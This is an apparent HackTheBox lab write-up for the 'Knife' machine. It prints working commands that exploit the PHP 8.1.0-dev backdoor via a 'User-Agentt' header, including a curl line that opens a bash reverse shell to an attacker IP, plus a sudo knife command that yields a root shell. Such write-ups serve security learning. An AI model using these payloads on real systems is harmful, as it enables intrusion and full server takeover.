---
title: "Knife HackTheBox Writeup: PHP Backdoor and Sudo Knife Abuse"
description: >-
  Knife HackTheBox Easy Linux machine writeup covering PHP 8.1.0-dev -
  'User-Agent' Remote Code Execution (RCE), Abusing Sudoers Privilege (Knife
  Binary) (Privilege Escalation), with practical enumerati
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - knife
  - penetration-testing
  - privilege-escalation
---

# Knife

{% embed url="https://app.hackthebox.com/machines/347" %}

{% hint style="warning" %}
Skills:

* PHP 8.1.0-dev - 'User-Agent' Remote Code Execution (RCE)
* Abusing Sudoers Privilege (Knife Binary) (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{EE253AC9-7772-41F8-9BF0-FEEA0B28310E}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (965).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.10.242 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{6265CB65-8828-40B2-8808-99EB369C51DA}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22.80)

<figure><img src="../../../.gitbook/assets/{6B2860F0-3B0F-47EE-BA9E-A790D67446EE}.png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV 10.10.10.242 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{3CD8FB85-8D30-4D80-941A-AE3D16241BF1}.png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (966).png" alt=""><figcaption></figcaption></figure>

With the **WhatWeb** tool, we identify a vulnerable version of PHP:

```bash
whatweb http://10.10.10.242
# Result: PHP 8.1.0-dev
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (967).png" alt=""><figcaption></figcaption></figure></div>

## **Exploitation - RCE via `User-Agent`**

A vulnerability associated with the PHP user agent for this version is identified.

{% embed url="https://www.exploit-db.com/exploits/49933" %}

A vulnerability in `User-Agent` allows remote code execution.

1. **Simple command execution**/ Send an HTTP request with a modified `User-Agent`:

```bash
curl -s -X GET http://10.10.10.242 -H "User-Agentt: zerodiumsystem('id');"
```

Result: The user group `james` appears in the response.

<figure><img src="../../../.gitbook/assets/image (969).png" alt=""><figcaption></figcaption></figure>

2. **Reverse Shell Obtained**/ Configure a listener on your machine:

```bash
nc -nvlp 443
```

Then send the command to execute a reverse shell:

```bash
curl -s -X GET http://10.10.10.242 -H "User-Agentt: zerodiumsystem('bash -c /"bash -i >& /dev/tcp/10.10.14.26/443 0>&1/"');"
```

<figure><img src="../../../.gitbook/assets/image (970).png" alt=""><figcaption></figcaption></figure>

3. **Improved shell experience**/ Rendre le terminal plus interactif :

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag User.txt

<figure><img src="../../../.gitbook/assets/image (971).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

**Analysis of Sudo permissions**

By running `sudo -l`, we observe that the user can run the `knife` binary as root:

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/{0CD289DE-20E3-4A68-90F7-809556CDC11A}.png" alt=""><figcaption></figcaption></figure></div>

This binary is referenced on GTFOBins as allowing privilege escalation.

{% embed url="https://gtfobins.github.io/gtfobins/knife/#sudo" %}

<figure><img src="../../../.gitbook/assets/{C093739F-84FF-462F-9D70-48951E7337C1}.png" alt=""><figcaption></figcaption></figure>

**Exploitation**

Use the above command to get a root shell.

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

<figure><img src="../../../.gitbook/assets/image (972).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (973).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{596F43C4-0308-44B2-93F2-FD4003DA47F5}.png" alt="" width="518"><figcaption></figcaption></figure>
